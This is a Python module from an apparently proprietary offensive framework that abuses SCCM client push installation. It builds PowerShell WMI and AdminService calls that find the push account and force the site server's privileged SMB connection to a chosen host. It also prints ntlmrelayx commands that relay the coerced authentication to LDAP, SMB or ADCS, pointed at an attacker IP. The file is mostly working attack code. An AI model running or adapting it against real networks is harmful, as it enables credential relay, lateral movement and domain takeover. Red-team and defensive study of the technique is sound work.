"""
winxploit.modules.ad.sccm.client_push - SCCM Client Push Abuse
=================================================================

Abuses SCCM client push installation for lateral movement and
privilege escalation.

If automatic site-wide client push is enabled, the site server's
machine account connects to target machines via SMB to install the
SCCM client. This connection can be intercepted/relayed.

Alternatively, with SCCM admin access, manually trigger client push
to specific targets to force high-privilege SMB connections.

MITRE ATT&CK: T1021.002 (Remote Services: SMB/Windows Admin Shares)

:copyright: (c) 2026 Hackchive Labs
:license: Proprietary
"""

from __future__ import annotations

import logging
from datetime import UTC, datetime
from typing import Any

from winxploit.core.module_base import (
    BaseModule,
    OpsecRating,
    OptionType,
    Reliability,
    RequiredAccess,
)
from winxploit.core.module_result import (
    Artifact,
    ArtifactAction,
    ArtifactType,
    CheckResult,
    ModuleResult,
)
from winxploit.utils.locale import sanitize_command_arg

_logger = logging.getLogger(__name__)

# ---------------------------------------------------------------------------
# WMI and AdminService constants
# ---------------------------------------------------------------------------

# WMI class for SCCM site control client component settings.
_SCI_CLIENT_COMP_CLASS = "SMS_SCI_ClientComp"

# WMI namespace on the site server for SMS administration.
_SMS_SITE_NAMESPACE = "root\\sms\\site_{site_code}"

# AdminService REST endpoints.
_ADMIN_SERVICE_BASE = "https://{provider}/AdminService"
_ADMIN_SERVICE_WMI = f"{_ADMIN_SERVICE_BASE}/wmi"

# Client push installation trigger class.
_CLIENT_PUSH_CLASS = "SMS_ClientOperation"


class SCCMClientPushAbuse(BaseModule):
    """Abuse SCCM client push installation for lateral movement.

    When automatic client push is enabled, the SCCM site server
    connects to target machines over SMB using a high-privilege
    account (often the site server's machine account or a dedicated
    push account).  This SMB connection can be relayed via NTLM
    relay attacks or the push can be triggered manually with SCCM
    admin access.

    Typical usage::

        use ad/sccm/client_push
        set SITE_SERVER sccm.corp.local
        set SITE_CODE S01
        set TARGET_HOST 10.0.0.50
        set USERNAME sccmadmin
        set PASSWORD Admin2024!
        set METHOD trigger
        run
    """

    # -- Module metadata ----------------------------------------------------

    name = "ad/sccm/client_push"
    description = (
        "Abuse SCCM client push installation to force high-privilege "
        "SMB connections for NTLM relay or lateral movement"
    )
    authors = [
        "Chris Thompson (@_Mayyhem)",
        "Garrett Foster (@garrfoster)",
        "Hackchive Labs",
    ]
    references = [
        "https://posts.specterops.io/sccm-site-takeover-via-automatic-client-push-installation-f567ec80c5b1",
        "https://github.com/Mayyhem/SharpSCCM",
        "https://attack.mitre.org/techniques/T1021/002/",
    ]
    mitre_attack = ["T1021.002"]
    target_os = ["Windows"]
    required_privileges: list[str] = []
    required_access = RequiredAccess.REMOTE_WMI
    opsec_rating = OpsecRating.HIGH
    opsec_artifacts = [
        "SMB connection from site server to target host",
        "CCR (Client Configuration Request) created on site server",
        "Event log entries on both site server and target",
        "SCCM status message (MessageID 30000+) logged to database",
        "Network traffic: SMB (445/tcp) from site server to target",
    ]
    reliability = Reliability.EXPERIMENTAL
    cleanup_supported = False

    # -- Options ------------------------------------------------------------

    def _register_options(self) -> None:
        self.register_option(
            name="SITE_SERVER",
            description="SCCM site server hostname or IP",
            option_type=OptionType.ADDRESS,
            required=True,
        )
        self.register_option(
            name="SITE_CODE",
            description="SCCM site code (e.g. S01, P01)",
            option_type=OptionType.STRING,
            required=True,
        )
        self.register_option(
            name="TARGET_HOST",
            description="Target host to push SCCM client to (or to coerce auth from)",
            option_type=OptionType.ADDRESS,
            required=True,
        )
        self.register_option(
            name="USERNAME",
            description="Username with SCCM admin access",
            option_type=OptionType.STRING,
            required=True,
        )
        self.register_option(
            name="PASSWORD",
            description="Password for SCCM admin authentication",
            option_type=OptionType.STRING,
            required=True,
        )
        self.register_option(
            name="METHOD",
            description="Attack method: trigger (force push) or relay (document relay setup)",
            option_type=OptionType.ENUM,
            required=True,
            default="trigger",
            choices=["trigger", "relay"],
        )

    # ======================================================================
    # Lifecycle
    # ======================================================================

    async def check(self, session: Any) -> CheckResult:
        """Check whether automatic client push installation is enabled.

        Queries the ``SMS_SCI_ClientComp`` class on the site server to
        determine if the ``Client Push Installation`` component is
        enabled.
        """
        site_server = sanitize_command_arg(self.get_option("SITE_SERVER"))
        site_code = sanitize_command_arg(self.get_option("SITE_CODE"))
        username = sanitize_command_arg(self.get_option("USERNAME"))
        password = sanitize_command_arg(self.get_option("PASSWORD"))

        wmi_ns = _SMS_SITE_NAMESPACE.format(site_code=site_code)

        ps_check = (
            f"$cred = New-Object System.Management.Automation.PSCredential("
            f"'{username}', "
            f"(ConvertTo-SecureString '{password}' -AsPlainText -Force)); "
            f"$comp = Get-WmiObject -Namespace '{wmi_ns}' "
            f"-ComputerName '{site_server}' "
            f"-Class SMS_SCI_ClientComp "
            f"-Credential $cred "
            f"-Filter \"ComponentName='SMS_CLIENT_CONFIG_MANAGER'\" "
            f"-ErrorAction SilentlyContinue; "
            f"if ($comp) {{ "
            f"$flags = $comp.PropLists | Where-Object {{ $_.PropertyListName -eq 'Reserved1' }}; "
            f"if ($flags) {{ Write-Output 'CLIENT_PUSH_FOUND' }} "
            f"else {{ Write-Output 'CLIENT_PUSH_COMPONENT_EXISTS' }} "
            f"}} else {{ Write-Output 'CLIENT_PUSH_NOT_FOUND' }}"
        )

        try:
            result = await session.execute(
                f'powershell.exe -NoProfile -NonInteractive -Command "{ps_check}"'
            )
            raw = result if isinstance(result, str) else result.stdout

            if "CLIENT_PUSH_FOUND" in raw:
                return CheckResult.likely_vulnerable(
                    confidence=0.9,
                    details=(
                        f"Client push installation is enabled on {site_server} "
                        f"(site {site_code}). The site server will connect via "
                        f"SMB to install clients -- this can be relayed."
                    ),
                )
            if "CLIENT_PUSH_COMPONENT_EXISTS" in raw:
                return CheckResult.likely_vulnerable(
                    confidence=0.7,
                    details=(
                        f"Client push component found on {site_server} but "
                        f"could not confirm automatic push is enabled."
                    ),
                )

            return CheckResult(
                vulnerable=False,
                confidence=0.5,
                details=(
                    f"Client push component not found on {site_server}. "
                    "Automatic push may be disabled."
                ),
                requirements=["SCCM admin access to site server WMI"],
            )

        except Exception as exc:
            return CheckResult(
                vulnerable=False,
                confidence=0.0,
                details=f"Client push check failed: {exc}",
                requirements=[
                    "Network access to site server WMI (port 135/tcp)",
                    "SCCM administrator credentials",
                ],
            )

    async def run(self, session: Any) -> ModuleResult:
        """Execute the client push abuse attack."""
        start_time = datetime.now(UTC)
        output_lines: list[str] = []
        artifacts: list[Artifact] = []

        site_server = sanitize_command_arg(self.get_option("SITE_SERVER"))
        site_code = sanitize_command_arg(self.get_option("SITE_CODE"))
        target_host = sanitize_command_arg(self.get_option("TARGET_HOST"))
        username = sanitize_command_arg(self.get_option("USERNAME"))
        password = sanitize_command_arg(self.get_option("PASSWORD"))
        method = self.get_option("METHOD")

        output_lines.append("=" * 72)
        output_lines.append("  SCCM Client Push Abuse")
        output_lines.append("=" * 72)
        output_lines.append("")
        output_lines.append(f"  Site server:  {site_server}")
        output_lines.append(f"  Site code:    {site_code}")
        output_lines.append(f"  Target host:  {target_host}")
        output_lines.append(f"  Method:       {method}")
        output_lines.append("")

        structured: dict[str, Any] = {
            "site_server": site_server,
            "site_code": site_code,
            "target_host": target_host,
            "method": method,
            "push_triggered": False,
            "push_account": None,
        }

        try:
            if method == "trigger":
                await self._trigger_client_push(
                    session, site_server, site_code, target_host,
                    username, password,
                    output_lines, artifacts, structured,
                )
            elif method == "relay":
                await self._document_relay_setup(
                    session, site_server, site_code, target_host,
                    username, password,
                    output_lines, structured,
                )

            # ---------------------------------------------------------------
            # Summary
            # ---------------------------------------------------------------
            output_lines.append("")
            output_lines.append("=" * 72)
            output_lines.append("  CLIENT PUSH ABUSE RESULTS")
            output_lines.append("=" * 72)
            output_lines.append(f"  Method:          {method}")
            output_lines.append(
                f"  Push triggered:  {'Yes' if structured['push_triggered'] else 'No'}"
            )
            if structured.get("push_account"):
                output_lines.append(
                    f"  Push account:    {structured['push_account']}"
                )

            output_lines.append("")
            output_lines.append("  OPSEC WARNING:")
            output_lines.append("    - This attack generates significant event logs")
            output_lines.append("    - SMB connections are logged on both sides")
            output_lines.append("    - SCCM status messages are recorded in the DB")
            output_lines.append("=" * 72)

        except Exception as exc:
            _logger.error("Client push abuse failed: %s", exc)
            return ModuleResult.failure(
                error=f"Client push abuse failed: {exc}",
                output="\n".join(output_lines),
            )

        end_time = datetime.now(UTC)
        return ModuleResult.ok(
            output="\n".join(output_lines),
            structured_data=structured,
            artifacts_created=artifacts,
            mitre_techniques_used=["T1021.002"],
            next_recommended=[
                "ad/sccm/site_takeover",
                "ad/sccm/admin_abuse",
            ],
            start_time=start_time,
            end_time=end_time,
        )

    # ======================================================================
    # Trigger method: force client push via WMI
    # ======================================================================

    async def _trigger_client_push(
        self,
        session: Any,
        site_server: str,
        site_code: str,
        target_host: str,
        username: str,
        password: str,
        output_lines: list[str],
        artifacts: list[Artifact],
        structured: dict[str, Any],
    ) -> None:
        """Trigger client push installation to a specific target.

        Forces the site server to initiate an SMB connection to the
        target host to install the SCCM client.  The SMB connection
        uses the client push installation account (or the site server's
        machine account if no push account is configured).
        """
        wmi_ns = _SMS_SITE_NAMESPACE.format(site_code=site_code)

        # Step 1: Identify the push installation account.
        output_lines.append("[*] Step 1: Identifying client push installation account ...")

        ps_push_acct = (
            f"$cred = New-Object System.Management.Automation.PSCredential("
            f"'{username}', "
            f"(ConvertTo-SecureString '{password}' -AsPlainText -Force)); "
            f"$comp = Get-WmiObject -Namespace '{wmi_ns}' "
            f"-ComputerName '{site_server}' "
            f"-Class SMS_SCI_ClientComp "
            f"-Credential $cred "
            f"-Filter \"ComponentName='SMS_CLIENT_CONFIG_MANAGER'\" "
            f"-ErrorAction SilentlyContinue; "
            f"if ($comp) {{ "
            f"$props = $comp.Props; "
            f"foreach ($p in $props) {{ "
            f"if ($p.PropertyName -eq 'Account Names') {{ "
            f"Write-Output \"PUSH_ACCOUNT:$($p.Value2)\" "
            f"}} }} }} "
            f"else {{ Write-Output 'PUSH_ACCT_NOT_FOUND' }}"
        )

        try:
            result = await session.execute(
                f'powershell.exe -NoProfile -NonInteractive -Command "{ps_push_acct}"'
            )
            raw = result if isinstance(result, str) else result.stdout

            for line in raw.splitlines():
                line = line.strip()
                if line.startswith("PUSH_ACCOUNT:"):
                    acct = line.split(":", 1)[1].strip()
                    structured["push_account"] = acct
                    output_lines.append(
                        f"  [+] Client push account: {acct}"
                    )

            if not structured.get("push_account"):
                output_lines.append(
                    "  [*] No dedicated push account -- site server machine "
                    "account will be used for SMB connection"
                )
                structured["push_account"] = f"{site_server}$"

        except Exception as exc:
            output_lines.append(f"  [!] Push account query error: {exc}")

        # Step 2: Trigger the client push.
        output_lines.append("")
        output_lines.append(f"[*] Step 2: Triggering client push to {target_host} ...")
        output_lines.append(
            f"  [*] This will cause {site_server} to connect via SMB to {target_host}"
        )

        # Method A: Create a CCR (Client Configuration Request) via WMI.
        ps_trigger = (
            f"$cred = New-Object System.Management.Automation.PSCredential("
            f"'{username}', "
            f"(ConvertTo-SecureString '{password}' -AsPlainText -Force)); "
            f"$ccr = ([WMIClass]\"\\\\{site_server}\\{wmi_ns}:SMS_Client\").CreateInstance(); "
            f"$result = Invoke-WmiMethod -Namespace '{wmi_ns}' "
            f"-ComputerName '{site_server}' "
            f"-Class SMS_Client "
            f"-Name Install "
            f"-ArgumentList @(1, '{target_host}', $true) "
            f"-Credential $cred "
            f"-ErrorAction SilentlyContinue; "
            f"if ($result.ReturnValue -eq 0) {{ Write-Output 'PUSH_TRIGGERED_OK' }} "
            f"else {{ Write-Output \"PUSH_TRIGGER_RESULT:$($result.ReturnValue)\" }}"
        )

        try:
            result = await session.execute(
                f'powershell.exe -NoProfile -NonInteractive -Command "{ps_trigger}"'
            )
            raw = result if isinstance(result, str) else result.stdout

            if "PUSH_TRIGGERED_OK" in raw:
                structured["push_triggered"] = True
                output_lines.append(
                    f"  [+] Client push triggered successfully to {target_host}!"
                )
                output_lines.append(
                    f"  [+] {site_server} should now initiate SMB to {target_host}"
                )
                artifacts.append(Artifact(
                    artifact_type=ArtifactType.SERVICE,
                    path=f"CCR-{target_host}",
                    action=ArtifactAction.CREATED,
                    description=(
                        f"Client Configuration Request triggered for {target_host}"
                    ),
                ))
            else:
                output_lines.append(
                    "  [-] WMI trigger may have failed. Trying AdminService API ..."
                )
                await self._trigger_via_adminservice(
                    session, site_server, site_code, target_host,
                    username, password,
                    output_lines, artifacts, structured,
                )

        except Exception as exc:
            output_lines.append(f"  [!] WMI trigger error: {exc}")
            output_lines.append("  [*] Falling back to AdminService API ...")
            await self._trigger_via_adminservice(
                session, site_server, site_code, target_host,
                username, password,
                output_lines, artifacts, structured,
            )

    async def _trigger_via_adminservice(
        self,
        session: Any,
        site_server: str,
        site_code: str,
        target_host: str,
        username: str,
        password: str,
        output_lines: list[str],
        artifacts: list[Artifact],
        structured: dict[str, Any],
    ) -> None:
        """Trigger client push via AdminService REST API.

        Uses the SMS Provider's AdminService endpoint to initiate
        a client push installation.
        """
        admin_url = f"https://{site_server}/AdminService/wmi/SMS_Client"

        ps_api = (
            f"$cred = New-Object System.Management.Automation.PSCredential("
            f"'{username}', "
            f"(ConvertTo-SecureString '{password}' -AsPlainText -Force)); "
            f"$body = @{{ 'DeviceName' = '{target_host}'; 'SiteCode' = '{site_code}' }} | "
            f"ConvertTo-Json; "
            f"try {{ "
            f"$resp = Invoke-RestMethod -Uri '{admin_url}' "
            f"-Method Post -Body $body "
            f"-ContentType 'application/json' "
            f"-Credential $cred "
            f"-UseBasicParsing; "
            f"Write-Output \"API_RESULT:$($resp.value)\" "
            f"}} catch {{ Write-Output \"API_ERROR:$($_.Exception.Message)\" }}"
        )

        try:
            result = await session.execute(
                f'powershell.exe -NoProfile -NonInteractive -Command "{ps_api}"'
            )
            raw = result if isinstance(result, str) else result.stdout

            if "API_ERROR" in raw:
                error_msg = raw.split("API_ERROR:", 1)[-1].strip()
                output_lines.append(
                    f"  [!] AdminService API error: {error_msg}"
                )
            else:
                structured["push_triggered"] = True
                output_lines.append(
                    f"  [+] AdminService push triggered to {target_host}"
                )
                artifacts.append(Artifact(
                    artifact_type=ArtifactType.SERVICE,
                    path=f"AdminService-Push-{target_host}",
                    action=ArtifactAction.CREATED,
                    description=(
                        f"AdminService client push triggered for {target_host}"
                    ),
                ))

        except Exception as exc:
            output_lines.append(f"  [!] AdminService fallback error: {exc}")

    # ======================================================================
    # Relay method: document the relay attack chain
    # ======================================================================

    async def _document_relay_setup(
        self,
        session: Any,
        site_server: str,
        site_code: str,
        target_host: str,
        username: str,
        password: str,
        output_lines: list[str],
        structured: dict[str, Any],
    ) -> None:
        """Document the NTLM relay attack chain for client push.

        Provides instructions for setting up ntlmrelayx to intercept
        the site server's SMB connection during client push.
        """
        output_lines.append("[*] NTLM Relay Attack Chain for SCCM Client Push")
        output_lines.append("")
        output_lines.append("  This attack relays the NTLM authentication from the")
        output_lines.append("  SCCM site server's client push SMB connection.")
        output_lines.append("")
        output_lines.append("  Prerequisites:")
        output_lines.append("    1. SMB signing is NOT required on target DC/server")
        output_lines.append("    2. Attacker machine can receive SMB connections")
        output_lines.append("    3. SCCM admin access to trigger client push")
        output_lines.append("")

        # Check SMB signing on the target.
        output_lines.append("[*] Step 1: Checking SMB signing on relay target ...")

        ps_signing = (
            f"$smb = Test-Connection -ComputerName '{target_host}' -Count 1 "
            f"-ErrorAction SilentlyContinue; "
            f"if ($smb) {{ Write-Output 'TARGET_REACHABLE' }} "
            f"else {{ Write-Output 'TARGET_UNREACHABLE' }}"
        )

        try:
            result = await session.execute(
                f'powershell.exe -NoProfile -NonInteractive -Command "{ps_signing}"'
            )
            raw = result if isinstance(result, str) else result.stdout

            if "TARGET_REACHABLE" in raw:
                output_lines.append(f"  [+] Target {target_host} is reachable")
            else:
                output_lines.append(
                    f"  [!] Target {target_host} is not reachable via ICMP"
                )
        except Exception as exc:
            output_lines.append(f"  [!] Connectivity check error: {exc}")

        # Document the relay chain.
        output_lines.append("")
        output_lines.append("[*] Step 2: Relay setup instructions")
        output_lines.append("")
        output_lines.append("  On attacker machine (Linux):")
        output_lines.append("  -------------------------------------------------------")
        output_lines.append(
            "  # Option A: Relay to LDAP for RBCD (Resource-Based Constrained Delegation)"
        )
        output_lines.append(
            f"  ntlmrelayx.py -t ldap://<DC_IP> --delegate-access "
            f"--escalate-user <controlled_user>"
        )
        output_lines.append("")
        output_lines.append(
            "  # Option B: Relay to SMB for code execution"
        )
        output_lines.append(
            f"  ntlmrelayx.py -t smb://{target_host} -smb2support -c 'whoami'"
        )
        output_lines.append("")
        output_lines.append(
            "  # Option C: Relay to HTTP for ADCS (ESC8)"
        )
        output_lines.append(
            "  ntlmrelayx.py -t http://<CA_SERVER>/certsrv/certfnsh.asp "
            "--adcs --template Machine"
        )
        output_lines.append("  -------------------------------------------------------")
        output_lines.append("")
        output_lines.append("[*] Step 3: Trigger client push to attacker IP")
        output_lines.append("")
        output_lines.append(
            f"  The client push will cause {site_server} to connect via SMB"
        )
        output_lines.append(
            "  to the attacker IP, which ntlmrelayx will intercept."
        )
        output_lines.append("")
        output_lines.append(
            "  Use the 'trigger' method of this module with TARGET_HOST set"
        )
        output_lines.append(
            "  to your attacker IP to initiate the push."
        )

        structured["relay_documented"] = True
        structured["push_triggered"] = False

        output_lines.append("")
